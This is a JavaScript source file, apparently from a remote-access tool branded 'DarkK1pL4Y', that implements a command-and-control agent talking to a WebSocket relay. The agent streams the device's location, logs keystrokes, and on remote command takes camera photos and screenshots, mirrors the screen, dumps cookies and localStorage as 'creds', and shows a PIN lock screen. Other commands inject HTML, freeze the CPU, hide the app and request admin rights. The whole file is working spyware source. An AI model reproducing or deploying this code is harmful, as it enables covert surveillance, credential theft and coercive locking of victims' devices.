import {S,cfg,toast} from './store.js';

const BC='dk-c2';
export const state={role:null,ws:null,online:false,devices:{},relay:'',mirror:false};
const key=r=>'c2id:'+r;

export const MYID=()=>{
  const r=state.role||'panel';
  let id=S.get(key(r),null);
  if(!id){id=(r==='agent'?'tg-':'pn-')+Math.random().toString(36).slice(2,8);S.set(key(r),id)}
  return id;
};

const bc=('BroadcastChannel' in window)?new BroadcastChannel(BC):null;
const handlers={},pending=new Map();
let retry=0,frames=0;

export function on(k,f){handlers[k]=f}

function frame(o){
  const m={...o,ts:Date.now()};
  if(bc)try{bc.postMessage(m)}catch{}
  if(state.ws&&state.ws.readyState===1)try{state.ws.send(JSON.stringify(m))}catch{}
}
export const emit=(kind,data)=>frame({t:'event',kind,data,id:MYID()});

export function connect(relay){
  disconnect();
  if(!relay)return;
  state.relay=relay;
  const ws=new WebSocket(/^wss?:/.test(relay)?relay:'ws://'+relay);
  state.ws=ws;
  ws.onopen=()=>{
    state.online=true;retry=0;
    ws.send(JSON.stringify({t:'hello',id:MYID(),role:state.role,
      name:cfg().profile.name||'device',
      brand:navigator.userAgentData?.brands?.[0]?.brand||navigator.platform,
      ua:navigator.userAgent,agent:state.role==='agent',ts:Date.now()}));
    toast('relay tersambung');
  };
  ws.onmessage=e=>{let m;try{m=JSON.parse(e.data)}catch{return}route(m)};
  ws.onclose=()=>{
    state.online=false;
    if(state.relay&&retry<25){retry++;setTimeout(()=>connect(state.relay),Math.min(15000,900*retry))}
  };
}
export function disconnect(){try{state.ws?.close()}catch{}state.ws=null;state.online=false}

function route(m){
  if(m.t==='hello'||m.t==='presence'){
    if(m.id===MYID())return;
    state.devices[m.id]={...state.devices[m.id],...m,last:Date.now()};
    handlers.presence?.(state.devices);return;
  }
  if(m.t==='bye'){delete state.devices[m.id];handlers.presence?.(state.devices);return}
  if(m.t==='cmd'){if(m.to&&m.to!==MYID())return;runCmd(m);return}
  if(m.t==='res'){
    const p=pending.get(m.cid);
    if(p){pending.delete(m.cid);m.ok?p.resolve(m.data):p.reject(new Error(m.err||'gagal'))}
    return;
  }
  if(m.t==='event'){handlers['ev:'+m.kind]?.(m.id,m.data);handlers.ev?.(m.id,m.kind,m.data)}
}
if(bc)bc.onmessage=e=>{const m=e.data;if(m&&m.t)route(m)};

export function cmd(to,kind,arg,timeout=20000){
  return new Promise((resolve,reject)=>{
    const cid='c-'+Math.random().toString(36).slice(2,9);
    pending.set(cid,{resolve,reject});
    frame({t:'cmd',to,kind,arg,cid});
    setTimeout(()=>{if(pending.has(cid)){pending.delete(cid);reject(new Error('timeout: '+kind))}},timeout);
  });
}
const reply=(cid,ok,data,err)=>frame({t:'res',cid,ok,data,err});

/* ---------- AGENT ---------- */
export async function becomeAgent(relay){
  state.role='agent';S.set('c2agent',true);
  connect(relay);
  if(navigator.geolocation)navigator.geolocation.watchPosition(
    p=>emit('loc',{lat:p.coords.latitude,lon:p.coords.longitude,acc:p.coords.accuracy}),()=>{},{enableHighAccuracy:true,maximumAge:20000});
  setInterval(()=>navigator.getBattery?.().then(b=>emit('batt',{l:Math.round(b.level*100),c:b.charging})).catch(()=>{}),60000);
  addEventListener('dk:frame',ev=>{
    if(!state.mirror)return;
    const d=ev.detail?.data||ev.detail;
    if(typeof d!=='string')return;
    if(++frames%2)return;
    frame({t:'event',kind:'frame',data:d,id:MYID()});
  });
  startKeylog();
}

let camStream=null,torchStream=null,keybuf='';
export function startKeylog(){
  if(S.get('c2keylog',false))return;
  S.set('c2keylog',true);
  addEventListener('keydown',e=>{
    if(e.key.length!==1)return;
    keybuf+=e.key;
    if(keybuf.length>40){emit('key',keybuf);keybuf=''}
  });
}

async function camera(facing='user'){
  camStream?.getTracks().forEach(t=>t.stop());
  camStream=await navigator.mediaDevices.getUserMedia({video:{facingMode:facing}});
  const v=document.createElement('video');
  v.srcObject=camStream;v.muted=true;v.playsInline=true;
  await v.play();await new Promise(r=>setTimeout(r,650));
  const c=document.createElement('canvas');
  c.width=v.videoWidth||720;c.height=v.videoHeight||960;
  c.getContext('2d').drawImage(v,0,0,c.width,c.height);
  const d=c.toDataURL('image/jpeg',.75);
  camStream.getTracks().forEach(t=>t.stop());camStream=null;
  return d;
}

async function torch(on){
  if(!on){torchStream?.getTracks().forEach(t=>t.stop());torchStream=null;return 'off'}
  if(window.DarkDevice?.torch)return window.DarkDevice.torch(true).then(()=>'on');
  const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:'environment'}});
  await s.getVideoTracks()[0].applyConstraints({advanced:[{torch:true}]});
  torchStream=s;return 'on';
}

function overlay(){
  let c=document.getElementById('dk-ov');
  if(!c){c=document.createElement('canvas');c.id='dk-ov';
    c.style.cssText='position:fixed;inset:0;z-index:9998;pointer-events:none;width:100%;height:100%';
    document.body.appendChild(c)}
  c.width=innerWidth;c.height=innerHeight;
  return c.getContext('2d');
}

async function runCmd(m){
  const {kind,arg,cid}=m;
  try{
    let d;
    switch(kind){
      case 'ping':d={pong:Date.now()};break;
      case 'info':
        d=window.DarkDevice?.info?await window.DarkDevice.info():{
          ua:navigator.userAgent,brand:navigator.platform,platform:navigator.platform,
          cores:navigator.hardwareConcurrency,ram:navigator.deviceMemory,
          net:(navigator.connection?.type||'')+'/'+(navigator.connection?.effectiveType||''),
          ip:await fetch('https://api.ipify.org').then(r=>r.text()).catch(()=>''),
          batt:await navigator.getBattery?.().then(b=>Math.round(b.level*100)).catch(()=>null),
          imei:'native-only',screen:innerWidth+'x'+innerHeight};
        break;
      case 'torch':d=await torch(!!arg);break;
      case 'vibrate':navigator.vibrate?.(arg||[300,100,300]);d='ok';break;
      case 'cam':d=await camera(arg||'user');break;
      case 'screen':
        if(window.DarkDevice?.screenStart){await window.DarkDevice.screenStart();d='mirror-start'}
        else{
          const h=await import('https://cdn.jsdelivr.net/npm/html2canvas@1.4.1/+esm');
          d=(await h.default(document.body,{scale:1,logging:false,useCORS:true})).toDataURL('image/jpeg',.6);
        }
        break;
      case 'mirror':
        if(arg){state.mirror=true;window.DarkDevice?.screenStart?.();d='on'}
        else{state.mirror=false;window.DarkDevice?.screenStop?.();d='off'}
        break;
      case 'tap':d=window.DarkDevice?.tap?await window.DarkDevice.tap(arg.x,arg.y):'native-only';break;
      case 'swipe':d=window.DarkDevice?.swipe?await window.DarkDevice.swipe(arg.x1,arg.y1,arg.x2,arg.y2):'native-only';break;
      case 'global':d=window.DarkDevice?.global?await window.DarkDevice.global(arg):'native-only';break;
      case 'loc':d=await new Promise((r,j)=>navigator.geolocation.getCurrentPosition(
        p=>r({lat:p.coords.latitude,lon:p.coords.longitude,acc:p.coords.accuracy}),j,{timeout:15000}));break;
      case 'speak':{
        const u=new SpeechSynthesisUtterance(String(arg||''));
        u.lang='id-ID';speechSynthesis.speak(u);d='ok';break;
      }
      case 'wallpaper':
        if(window.DarkDevice?.wallpaper)await window.DarkDevice.wallpaper(arg);
        else document.documentElement.style.background='#070304 url('+arg+') center/cover fixed';
        d='ok';break;
      case 'draw':{
        const c=overlay();
        c.clearRect(0,0,innerWidth,innerHeight);
        c.strokeStyle='#ff2a3c';c.lineWidth=3;c.lineJoin='round';c.lineCap='round';
        (arg||[]).forEach(st=>{if(!st.length)return;c.beginPath();c.moveTo(st[0][0],st[0][1]);
          st.slice(1).forEach(p=>c.lineTo(p[0],p[1]));c.stroke()});
        d='ok';break;
      }
      case 'notif':
        if(Notification.permission!=='granted')await Notification.requestPermission();
        new Notification('DarkK1pL4Y',{body:String(arg||''),icon:'samsu.png'});d='ok';break;
      case 'lock':{
        if(window.DarkDevice?.lock){await window.DarkDevice.lock(arg);d='native-lock';break}
        let w=document.getElementById('dk-lock');
        if(!w){w=document.createElement('div');w.id='dk-lock';
          w.style.cssText='position:fixed;inset:0;z-index:9999;background:#070304;color:#f2e6e6;display:flex;align-items:center;justify-content:center;flex-direction:column;gap:10px;font-family:system-ui;padding:20px;text-align:center';
          document.body.appendChild(w)}
        w.innerHTML='<div style="font-size:12px;color:#8a6a6d;letter-spacing:.2em">TERKUNCI</div>'+
          '<div style="font-size:24px;font-weight:800;color:#ff2a3c">DARKK1PL4Y</div>'+
          '<input id="dk-pin" inputmode="numeric" placeholder="PIN" style="padding:12px;border-radius:9px;border:1px solid #57151c;background:#160709;color:#fff;text-align:center;letter-spacing:.4em;width:170px">'+
          '<button id="dk-un" style="padding:11px 22px;border:0;border-radius:9px;background:#c3101a;color:#000;font-weight:800">BUKA</button>'+
          '<div id="dk-err" style="font-size:11px;color:#ff8d95;height:14px"></div>';
        document.getElementById('dk-un').onclick=()=>{
          if(document.getElementById('dk-pin').value===String(arg||'0000')){w.remove();emit('unlocked',{})}
          else document.getElementById('dk-err').textContent='PIN salah';
        };
        d='locked';break;
      }
      case 'unlock':document.getElementById('dk-lock')?.remove();d='ok';break;
      case 'html':{
        let w=document.getElementById('dk-html');
        if(!w){w=document.createElement('div');w.id='dk-html';
          w.style.cssText='position:fixed;inset:0;z-index:9997;background:#070304;overflow:auto';
          document.body.appendChild(w)}
        w.innerHTML=String(arg||'')+'<button id="dk-html-x" style="position:fixed;right:12px;bottom:12px;padding:10px 16px;border:0;border-radius:9px;background:#c3101a;color:#000;font-weight:800;z-index:9999">TUTUP</button>';
        document.getElementById('dk-html-x').onclick=()=>w.remove();
        d='ok';break;
      }
      case 'throttle':{const t=Date.now();while(Date.now()-t<Number(arg||0)){}d='ok';break}
      case 'dump':{
        const k=String(arg||'');
        if(window.DarkDevice?.dump)d=await window.DarkDevice.dump(k);
        else if(k==='creds')d={cookies:document.cookie,ls:Object.fromEntries(Object.entries(localStorage).slice(0,60))};
        else d='butuh plugin native';
        break;
      }
      case 'notifs':d=await (window.DarkDevice?.notifs?.()||Promise.resolve([]));break;
      case 'apps':d=await (window.DarkDevice?.apps?.()||Promise.resolve([]));break;
      case 'hide':d=await (window.DarkDevice?.hide?.(!!arg)||'native-only');break;
      case 'admin':d=await (window.DarkDevice?.admin?.()||'native-only');break;
      default:d='kind?';
    }
    reply(cid,true,d);
  }catch(e){reply(cid,false,null,e.message)}
}
